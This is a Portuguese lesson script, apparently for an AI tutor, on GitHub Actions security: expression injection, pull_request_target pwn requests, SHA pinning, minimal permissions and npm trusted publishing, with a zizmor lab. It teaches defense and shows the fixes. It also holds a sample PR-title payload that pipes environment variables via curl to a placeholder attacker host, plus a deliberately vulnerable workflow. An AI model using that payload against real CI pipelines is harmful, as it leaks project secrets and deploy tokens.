---
name: aula-8-6
description: Aula 8.6, CI/CD e GitHub Actions. O CI como alvo, injeção por expressão, pull_request_target depois de 2025 e 2026, pin por SHA e token mínimo, e trusted publishing com proveniência; zizmor nos workflows do aluno. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 8.6: CI/CD e GitHub Actions

**Goal:** o aluno sabe por que o CI é o alvo preferido, acha e corrige injeção por expressão, entende o que mudou no `pull_request_target` em 2025 e 2026 e o que continua perigoso, fixa ações de terceiros por SHA com `permissions:` mínimo, e publica sem token fixo, por OIDC, com proveniência; e audita os próprios workflows com o zizmor até não sobrar achado alto.

Contexto para discorrer, do seu jeito: existe um computador que o aluno quase nunca vê. Toda vez que alguém faz push, ele liga, baixa o projeto, instala centenas de pacotes de estranhos, roda os testes e publica o site. Para publicar, ele tem as chaves de produção. Ninguém fica olhando. Se você fosse o atacante, atacaria o servidor do cliente, cheio de defesas, ou esse computador?

Muita gente trata o arquivo do GitHub Actions como receita copiada: "funcionou, não mexe". Ele é código que roda com mais poder do que qualquer rota do app, e quase ninguém o revisa. A 8.5 ensinou a ler um PR antes de aceitar; aqui ele descobre que, com um workflow mal escrito, um PR faz estrago **antes** de alguém ler.

O fio: o que esse computador guarda; como um título de PR vira comando nele; o gatilho que entrega as chaves ao código de estranhos; como reduzir o que cada peça alcança; e como publicar sem guardar chave nenhuma. Montar o pipeline é da Infraestrutura 8.1; a segurança dele é desta aula. Se o tempo apertar, deixe de fora os "Para ir mais fundo" e o complemento s1ngularity do caso real. Fica para depois: a máquina e o token do dev (10.1) e o pipeline com todas as ferramentas (15.1).

## Antes de começar

- **CI:** o robô que roda tarefas quando algo acontece no repositório. No GitHub se chama **Actions**, e a receita é um arquivo em `.github/workflows/`, o **workflow**.
- **As peças do workflow:** ele tem **jobs**; cada job roda numa máquina descartável, o **runner**; cada job tem **passos**, que são um comando (`run:`) ou uma ação pronta de alguém (`uses:`).
- **Fork:** a cópia que qualquer pessoa faz de um repositório público. Dela sai um PR para o original, sem pedir licença a ninguém.
- **Dependência é código de um estranho** (8.3), e **token curto por OIDC** (8.2): em vez de guardar uma chave, o job prova quem é e recebe uma que expira.

## Como explicar

### ci-e-alvo

**Comece por:** abra (ou imagine) um workflow de deploy do aluno. "Liste tudo o que esta máquina consegue fazer no seu nome." Ele costuma dizer "publicar o site". Continue a lista com ele.

**A ideia:** o CI junta duas coisas que deveriam ficar longe uma da outra.

A primeira são **as chaves**: o token de deploy, a chave secreta do Supabase para as migrations, a credencial de nuvem, o token que publica no npm. Mais uma que ninguém cadastrou: o `GITHUB_TOKEN`, que o GitHub cria sozinho para cada job e que pode, conforme a configuração, escrever no repositório.

A segunda é **código de estranhos**: cada `uses:` é um programa de outra pessoa, e cada `npm ci` roda o que os pacotes mandarem. Tudo na mesma máquina, com o mesmo usuário.

**Mostre:** pergunte, linha por linha, "esta aqui consegue ler a chave?".

```yaml
# .github/workflows/deploy.yml
on: push
jobs:
  deploy:
    runs-on: ubuntu-latest
    env:
      CHAVE_DEPLOY: ${{ secrets.CHAVE_DEPLOY }}     # vale para o job inteiro
    steps:
      - uses: actions/checkout@v7                   # consegue
      - uses: fulano/cache-rapido@v2                # consegue: código de alguém que você não conhece
      - run: npm ci                                 # consegue: o postinstall de cada pacote
      - run: npm run deploy                         # consegue, e é o único que precisava
```

Um só deles ser malicioso já basta. O primeiro conserto não custa nada: pôr a chave só no passo que a usa. O segundo é separar em dois jobs, um que instala e testa sem chave nenhuma, e um que só publica.

**Onde confunde:** "os segredos ficam escondidos, o log mostra `***`". O GitHub troca por `***` o texto **exato** do segredo. Se o código malicioso imprime o segredo codificado, o log mostra o codificado, e qualquer um desfaz. Em repositório público, o log é público. Foi assim no caso real desta aula.

**Se ele travar:** o porteiro de um prédio com a chave de todos os apartamentos, que abre a porta para qualquer entregador porque "é só deixar o pacote". Assaltar um apartamento é difícil; virar entregador, não.

**Para ir mais fundo:** segredo só no passo reduz, e não zera: uma ação maliciosa pode alterar um arquivo que o passo seguinte vai executar, ou ler a memória do processo do runner, como fez a do caso real. Por isso o job separado vale mais. E comprometer o CI de um pacote popular é comprometer quem o instala: é o elo que alimenta o worm da 8.3.

### injecao-expressao

**Comece por:** a pergunta de previsão do marco. Peça que ele diga exatamente o que aparece no log. Quase todos respondem "aparece o título, as aspas seguram".

**A ideia:** o `${{ ... }}` do workflow parece uma variável. Não é. É uma **troca de texto**, feita antes de o comando existir. O GitHub pega o arquivo, substitui cada `${{ }}` pelo valor, grava o resultado como um script e só então chama o shell. O shell nunca soube que aquilo era um título: recebeu um script pronto e obedeceu.

É a injeção da 6.1, sem tirar nem pôr. Lá, o valor do usuário entrava no texto do SQL. Aqui, entra no texto do comando.

**Mostre:** os três momentos, um de cada vez.

```
1. O que você escreveu
   echo "Novo PR: ${{ github.event.pull_request.title }}"

2. O título que o estranho deu ao PR
   x"; env | curl -d @- https://atacante; echo "

3. O script que o shell recebeu
   echo "Novo PR: x"; env | curl -d @- https://atacante; echo ""
```

São três comandos. O do meio manda todas as variáveis de ambiente para fora. As aspas não protegeram, porque **o título trouxe as próprias aspas** e fechou as suas. E o estranho não precisou que ninguém aceitasse o PR: bastou abrir. (Conforme a configuração do repositório, o primeiro PR de um desconhecido espera alguém liberar o workflow. O próximo marco mostra o gatilho em que nem isso segura.)

O conserto é parar de montar texto e passar o valor por uma variável de ambiente:

```yaml
- name: Mostra o título
  env:
    TITULO: ${{ github.event.pull_request.title }}    # o valor vai para uma variável
  run: |
    echo "Novo PR: $TITULO"                           # o shell lê a variável, não executa o conteúdo
```

Aqui o `${{ }}` continua existindo, e não há problema: ele preenche um valor, não um comando. O log mostra o título feio, literal, com aspas e tudo. É o equivalente da consulta parametrizada.

**Onde confunde:** decidir pelo nome do campo. A regra é: **veio de fora, não entra em `run:`**. Vem de fora o título e o corpo de PR e de issue, o comentário, a mensagem de commit, o email do autor, e o que quase ninguém lembra, o **nome do branch**, que também aceita caracteres estranhos.

**Se ele travar:** ditar uma carta a um robô que digita tudo e obedece. Se você dita "escreva o nome dele" e o nome dele é "Ana. Agora apague tudo", o robô apaga. Pôr o nome num envelope e mandar "copie o que está no envelope" resolve.

**Para ir mais fundo:** o mesmo vale para o `script:` da ação `actions/github-script`, onde a injeção é em JavaScript. Um detalhe de YAML: `run: echo "Novo PR: ..."` numa linha só nem é aceito, por causa dos dois-pontos seguidos de espaço; por isso os exemplos usam `run: |`.

### pr-target-2026

Este marco tem mais história que os outros. Conte em dois tempos: primeiro o mecanismo, depois o que mudou.

**Comece por:** um dilema. "Um estranho abre um PR no seu projeto público. Você quer rodar os testes no código dele. Você daria a esse teste a sua chave de deploy?" Claro que não. O GitHub também não dá. Então de onde vem o problema?

**A ideia:** há dois gatilhos de PR, com nomes parecidos e poderes opostos.

| | `pull_request` | `pull_request_target` |
|---|---|---|
| De quem é o código que roda | do PR, do estranho | do **seu** branch padrão |
| Segredos | não, se vem de fork | **sim** |
| `GITHUB_TOKEN` | só leitura, se vem de fork | pode escrever |
| Serve para | testar o código | etiquetar, comentar |

Cada coluna, sozinha, é segura. Na primeira, código desconhecido sem chave. Na segunda, chave com código seu. O desastre é **misturar**: usar o gatilho que tem as chaves e mandar buscar o código do PR. Alguém faz isso quando o teste precisa de um segredo e "não funciona" com o `pull_request`. A partir daí, qualquer pessoa do mundo roda código com as chaves do projeto, só abrindo um PR. O ataque tem nome, *pwn request*.

**Mostre:**

```yaml
on: pull_request_target                     # gatilho COM as chaves
jobs:
  testar:
    runs-on: ubuntu-latest
    env:
      DEPLOY_TOKEN: ${{ secrets.DEPLOY_TOKEN }}
    steps:
      - uses: actions/checkout@v7
        with:
          ref: ${{ github.event.pull_request.head.sha }}   # 1. traz o código do estranho
          allow-unsafe-pr-checkout: true                   # 2. desliga a proteção que reclamou
      - run: npm ci && npm test                            # 3. executa o código do estranho
```

Trazer o arquivo não faz mal; **executar** faz, e "executar" é mais largo do que parece. Um `npm ci` roda o `postinstall` que o PR acrescentou; um `npm test` roda o teste que ele escreveu.

Agora as mudanças. O GitHub fechou o caminho fácil em etapas:

| Desde | O que mudou |
|---|---|
| 08/12/2025 | o workflow e o checkout padrão desse gatilho vêm sempre do branch padrão; um workflow velho e vulnerável, esquecido em outro branch, deixou de servir |
| 18/06/2026 | o `actions/checkout` v7 **recusa** trazer código de PR de fork nesse gatilho e no `workflow_run` disparado por um PR; em 20/07/2026 a recusa chegou às versões anteriores, da v2 à v6 |
| 02/12/2026 | em repositório **público** sem política de eventos própria, o gatilho é bloqueado por padrão |

**Onde confunde:** "então acabou". O que continua aberto, e é o que ele procura nos próprios repositórios:

- Repositório **privado** que aceita PR de fork: o bloqueio não vale para ele.
- O workflow que alguém liberou por política, ou o `allow-unsafe-pr-checkout: true` posto para o erro sumir.
- Código trazido sem o `actions/checkout`, por `gh pr checkout` ou `git fetch`.
- Os gatilhos parentes, que também têm segredos. No `issue_comment`, a recusa do checkout não vale. No `workflow_run`, ela vale, mas o arquivo que os testes do PR produziram ainda pode entrar e ser executado.
- A injeção do marco anterior, que não precisa de checkout nenhum.

**Se ele travar:** a conta de dois ingredientes. Pergunte só: "este job tem chave?" e "este job executa código do PR?". Um sim é tranquilo. Dois sins é o problema, qualquer que seja o nome do gatilho.

**Para ir mais fundo:** a opção "exigir aprovação para colaboradores externos" segura os workflows de `pull_request`, e não os de `pull_request_target`, segundo a Wiz. A recusa do checkout mora *dentro* da ação: quem fixou por SHA uma versão anterior a julho de 2026 ficou sem ela. Desde 26/06/2026, gatilhos desse tipo só leem o cache, para um PR não envenenar o do branch principal. O padrão seguro para "testar e depois comentar" são dois workflows: um `pull_request` sem segredo e um `workflow_run` que trata o resultado do primeiro como dado, e nunca o executa.

### pin-e-permissoes

**Comece por:** `uses: fulano/cache-rapido@v2`. "Você revisou essa ação em março. O que garante que hoje ela é a mesma?" Nada: `v2` é um nome, e o dono pode apontá-lo para outro código quando quiser. Quem roubar a conta dele também.

**A ideia:** são três defesas. Não são versões melhores umas das outras; cada uma responde a uma pergunta diferente.

1. **O código que roda é o que eu revisei?** Troque a etiqueta pelo **SHA completo** do commit, o número que identifica aquele conteúdo e mais nenhum. Etiqueta se move; SHA, não.
2. **Se ele for malicioso, o que o token dele alcança?** `permissions:` diz o que o `GITHUB_TOKEN` pode fazer. Comece com nada e devolva só o necessário a cada job.
3. **O que existe ali para roubar?** Com OIDC, o job prova quem é e recebe uma credencial que dura minutos (8.2). Não há chave fixa guardada.

**Mostre:**

```yaml
permissions: {}                       # o workflow começa sem poder nenhum
jobs:
  testar:
    runs-on: ubuntu-latest
    permissions:
      contents: read                  # só o que este job precisa
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false  # não deixa o token guardado no disco do runner
      - run: npm ci && npm test
```

O comentário `# v7.0.1` é para gente e para o Dependabot, que atualiza o SHA e o comentário juntos.

Use agora a pergunta de aplicação do marco, e cobre as três respostas em separado.

**Onde confunde:** "fixei por SHA, então está seguro". Ficou igual, não ficou seguro. O SHA congela também o defeito: quem fixou um `actions/checkout` antigo ficou sem a proteção de julho de 2026. Pin pede atualização, de preferência por PR do Dependabot, que ele lê. Outro engano é copiar o SHA de um lugar qualquer: um commit feito num **fork** aparece pelo endereço do repositório original. Confira na página da ação que ele pertence a uma versão dela.

**Se ele travar:** contratar alguém para entrar na sua casa. O SHA é conferir o documento: é a mesma pessoa que você entrevistou? O `permissions:` é dizer em que cômodos ela entra. O OIDC é não deixar dinheiro na gaveta.

**Para ir mais fundo:**
- **Lockfile de workflow** (disponível para todos desde 28/10/2026): `.github/workflows/actions.lock`, gerado pela extensão `gh actions-lock`. Fixa também as ações que as suas ações chamam, confere a identidade do repositório na execução e recusa commit que só existe em fork. A doc do GitHub o prefere ao SHA no arquivo. Não cobre workflow reutilizável.
- O GitHub tem uma política para exigir cada um: "Require actions to be pinned to a full-length commit SHA" e "Require lockfile". Ligada, o workflow que não cumpre não roda.
- Repositório criado antes de fevereiro de 2023 pode ainda ter o `GITHUB_TOKEN` com escrita por padrão.
- O Dependabot não emite alerta de vulnerabilidade para ação fixada por SHA, só para versão semântica.
- CODEOWNERS em `.github/workflows`, para toda mudança ali pedir um revisor; e impedir que o Actions crie ou aprove PR.
- Runner próprio (*self-hosted*) quase nunca em repositório público, diz a doc: a máquina é sua e não nasce limpa a cada job.

### trusted-publishing

**Comece por:** "qual é a melhor maneira de guardar o token que publica o seu pacote?". Deixe ele propor cofre, rotação, 2FA. Depois: e se não houvesse token?

**A ideia:** o worm da 8.3 vive de uma coisa só: um token de publicação guardado em algum lugar, na máquina do dev ou no CI. Toda defesa que protege o token aposta que ninguém vai achá-lo. O ***trusted publishing*** muda a pergunta. O aluno diz ao npm uma vez: "confie no workflow `publicar.yml`, do repositório tal". Na hora de publicar, o GitHub atesta, com assinatura, que é esse workflow que está rodando, e o npm aceita aquela publicação. Nada fica guardado antes nem depois.

**Mostre:** o que muda no arquivo.

```diff
 jobs:
   publicar:
     permissions:
       contents: read
+      id-token: write          # deixa o job pedir ao GitHub a prova de quem ele é
     steps:
-      - run: npm publish
-        env:
-          NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}
+      - run: npm stage publish   # a versão espera uma pessoa aprovar com 2FA
```

O job ganhou a prova de identidade e perdeu o token. E o `npm stage publish` não publica na hora: deixa a versão numa área de espera, até uma pessoa conferir e aprovar com 2FA. Assim, nem um CI tomado publica sozinho. É o padrão das configurações novas; para publicar direto, com `npm publish`, marque essa permissão na configuração. Sem ela marcada, o npm recusa.

Depois de funcionar, falta a metade que todos esquecem: apagar o token antigo e marcar no pacote a opção "Require two-factor authentication and disallow tokens". Sem isso, a porta velha continua aberta ao lado da nova.

Vem um bônus. No GitHub e no GitLab, o pacote sai com **proveniência**: uma declaração assinada que diz de qual repositório, commit e workflow ele foi construído. É a resposta ao xz da 8.3, em que o pacote distribuído não era o que estava no git. Com ela, dá para perguntar "isto saiu mesmo deste código?".

**Onde confunde:** "tem proveniência, então é seguro". Ela diz **de onde veio**, não se é bom: código malicioso que entrou no repositório sai com proveniência perfeita. E ela não impede ninguém de instalar uma versão sem proveniência. No caso do Nx, a falta dela ajudou a equipe a perceber que as versões não vinham do CI dela, e mesmo assim elas foram instaladas.

**Se ele travar:** a encomenda com remetente conferido pelos Correios. Você sabe quem mandou e de onde saiu; o que há na caixa é outra pergunta.

**Para ir mais fundo:** `npm publish` por OIDC pede npm 11.5.1, e `npm stage publish` pede 11.15.0, ou mais novos; os dois pedem Node 22.14.0. Se o comando não existir no runner, confira `npm --version`. A configuração nova expira se a primeira publicação não acontecer em 2 dias. O runner tem de ser o do próprio GitHub, GitLab ou CircleCI na nuvem, não o auto-hospedado. O `npm stage publish` é o padrão desde 03/09/2026; configuração mais antiga pode ter o `npm publish` direto liberado. A proveniência automática não sai no CircleCI nem de repositório privado; quem a assina é o Sigstore, um serviço público que guarda cada assinatura num registro aberto. O SLSA é a régua: no nível 1 a proveniência existe; no 2 ela é assinada por uma plataforma de build; no 3 a plataforma é endurecida contra adulteração durante o build.

## Marcos

`node .claude/scripts/trilha.js milestone 8.6 <id>`:

- `ci-e-alvo`: ele lista o que o CI dele guarda e o que um job comprometido alcança.
- `injecao-expressao`: ele reconhece entrada do atacante dentro de `run:` e corrige por variável de ambiente. *Previsão, antes:* um workflow roda `echo "Novo PR: ${{ github.event.pull_request.title }}"`. O que acontece com o título `x"; env | curl -d @- https://atacante; echo "`? Caça quem acha que as aspas protegem.
- `pr-target-2026`: ele sabe o que mudou em 2025 e em 2026 e o que continua perigoso. *Conceito:* em dezembro, o robô que rotula PR de fork parou no repositório público do seu cliente, e um colega quer criar a política que libera o `pull_request_target`. O que você lê no workflow antes de aceitar? Resposta: se ele traz o código do PR por qualquer meio e o executa; se põe título ou corpo dentro de `run:`; e que segredos e permissões o job tem. Se só rotula, libere para aquele arquivo, e não para todos. Caça quem libera para o erro sumir, sem ver se o workflow traz e executa o código do PR.
- `pin-e-permissoes`: ele fixa ações por SHA (ou lockfile), escreve `permissions:` mínimo e tira o token do disco. *Aplicação:* um workflow de deploy usa uma ação de terceiro por tag, o `GITHUB_TOKEN` com escrita e uma chave fixa da AWS nos segredos. Hoje reapontaram a tag. O que o atacante leva, e o que o SHA, o `permissions:` e o OIDC tirariam dele, um de cada vez? Resposta: com o SHA, o código dele não entra; com o `permissions:`, entra e não escreve no repositório; com o OIDC, entra e não acha chave que sirva amanhã, mas ainda pode usar a credencial curta enquanto o job roda. Caça quem acha que uma das três defesas dispensa as outras.
- `trusted-publishing`: ele explica por que publicar por OIDC tira o combustível do worm e o que a proveniência prova e não prova.

## Caso real

Conte depois de `pin-e-permissoes`. A `tj-actions/changed-files` era uma ação pequena e útil, usada por mais de 23 mil repositórios. Em março de 2025, alguém reapontou **todas** as etiquetas dela para um commit malicioso. Quem usava `@v45`, ou qualquer outra, passou a rodar o código novo sem mudar uma linha. Ele lia os segredos na memória do runner e os imprimia no log, codificados, e por isso o `***` não os escondeu. Em repositório público, estava à vista de todos.

Como alguém ganhou o poder de mover as etiquetas? A investigação da Unit 42 voltou passo a passo. Tudo começou em dezembro de 2024, num outro projeto, o SpotBugs, com um PR malicioso contra um workflow `pull_request_target` que vazou o token de um mantenedor. Esse acesso levou ao de outro, até uma ação que a tj-actions usava por tabela, a `reviewdog/action-setup`. O alvo inicial parece ter sido a Coinbase, cujos segredos o atacante não conseguiu usar. Peça que ele aponte, na história, cada marco da aula.

Complemento, s1ngularity (agosto de 2025): no Nx, um workflow `pull_request_target` ecoava o título do PR sem tratamento. Um PR com comandos no título deu ao atacante o `GITHUB_TOKEN` com escrita, uma configuração antiga do repositório; com ele, disparou o workflow de publicação e levou o token do npm. As versões falsas ficaram quatro horas no ar e usavam até as CLIs de IA da vítima para procurar segredos. O Nx passou a publicar por trusted publishing.

## Laboratório

★ Recomendado. Na oficina, outra janela. Uma hora, fora do relógio da aula. A caixa não tem token do GitHub, de propósito: só o passo 5, que é opcional, precisa da conta dele. Para começar, no computador, na pasta da sala: `node oficina-kit/devcontainer/caixa.mjs subir` e `node oficina-kit/devcontainer/caixa.mjs entrar` (na VM, `multipass shell oficina`). Os comandos rodam na caixa, em `~/oficina/kit`.

1. **Ver a injeção.** A troca de texto se vê no terminal. A primeira linha faz o papel do GitHub e grava o script; a segunda é o shell obedecendo. Preveja antes o que a segunda imprime:

   ```bash
   TITULO='x"; echo "INJETADO-$((6*7))'; echo "echo \"Novo PR: $TITULO\"" > /tmp/gerado.sh; cat /tmp/gerado.sh
   bash /tmp/gerado.sh
   ```

   *Esperado:* `Novo PR: x` e, na linha de baixo, `INJETADO-42`. O shell fez a conta, então executou o título. *Se sair `$((6*7))` sem a conta:* as aspas mudaram na cópia; cole o bloco inteiro outra vez.
2. **Analisar o repositório de teste.** Ele tem dois workflows ruins: um `pull_request_target` que escreve o título e executa o código do PR, e um de publicação sem `permissions:`.

   ```bash
   lab-8-6/preparar.sh
   lab-8-6/zizmor.sh ~/oficina/repo-teste --min-severity high
   ```

   O zizmor é um SAST só para workflows. *Esperado:* sete achados altos: cinco `unpinned-uses` (ação por etiqueta), um `dangerous-triggers` e um `template-injection`. Ache, no arquivo, a linha de cada um.
3. **Corrigir.** Edite os dois arquivos em `~/oficina/repo-teste/.github/workflows/` até não sobrar achado alto: ação por SHA, `permissions:` no topo, título por variável de ambiente (`env:` e `"$TITULO"`). Os testes passam para um workflow `pull_request`, sem segredo. O SHA de uma ação sai sem conta nem token: `git ls-remote https://github.com/actions/checkout 'refs/tags/v4' 'refs/tags/v4^{}'`; use o código de 40 letras e números. Se vierem duas linhas, vale a que termina em `^{}`. Deixe a versão num comentário: `@<código> # v4`. *Esperado:* `lab-8-6/verificar.sh ~/oficina/repo-teste` termina em `8.6: passa`. O zizmor marca **todo** `pull_request_target` como alto, até um bem escrito; aqui ele não é necessário, então saia dele. Num projeto em que seja, o caminho é um comentário `# zizmor: ignore[dangerous-triggers]` com o motivo ao lado, e uma revisão.
4. **Auditar os seus.** Leve um repositório seu por `git bundle`, como na 8.1, e rode `lab-8-6/zizmor.sh <pasta> --min-severity high`, depois sem o filtro. *Esperado:* quase todo repositório mostra `unpinned-uses`. Se a resposta for `não tem .github/workflows`, ele não olhou nada: isso não é "sem achados". E no GitHub, nos repositórios públicos dele: em Settings, na seção Actions, abra Policies. Há política que libere `pull_request_target`? Para qual arquivo?
5. **No GitHub de verdade (opcional).** Com um repositório **privado** e vazio, criado só para isto, o `lab-8-6/LEIA.md` mostra como enviar o `repo-teste` original. Crie um ramo, abra um PR com o título `teste"; echo "INJETADO-$((6*7))` e preveja o log. *Esperado:* a linha `INJETADO-42`. Envie a correção do passo 3 e repita: o título sai literal. *Se o workflow não rodar:* o arquivo ainda não está no ramo padrão. No fim, apague o repositório.

Ele traz: a saída do zizmor antes e depois, o diff dos workflows (`git -C ~/oficina/repo-teste diff`) e a resposta sobre os públicos. Passa se o `verificar.sh` passa, e ele sabe dizer o que cada correção impede e se algum repositório público dele libera `pull_request_target`.

**Sem o kit à mão**, o passo 1 roda em qualquer terminal com `bash`, e o zizmor roda nos workflows dele pela imagem oficial, na pasta do projeto:

```bash
docker run --rm -v "${PWD}:/w" ghcr.io/zizmorcore/zizmor:1.33.1 --offline --min-severity high /w
```

## Para fixar

No fim, ele deveria conseguir dizer, sem olhar:

- O CI tem as minhas chaves e roda código de estranhos na mesma máquina. Cada job recebe só a chave que usa.
- `${{ }}` é troca de texto. O que vem de fora vai para `env:`, nunca para dentro de `run:`.
- Job com chave e código de PR não se misturam, qualquer que seja o gatilho. O bloqueio de 2026 não cobre repositório privado.
- O SHA garante que o código é o mesmo, o `permissions:` limita o que ele alcança, o OIDC tira o que havia para roubar.
- Proveniência diz de onde o pacote veio, não se ele é bom.

Onde isso entra: hoje, ele abre o workflow de deploy mais antigo que tem e responde três perguntas. Que chaves este job lê? De quem é cada `uses:`? Algum texto de fora entra num `run:`?

Próxima: Q8, Quiz do Módulo 8. São dez cenários que misturam as seis aulas, em chat novo.
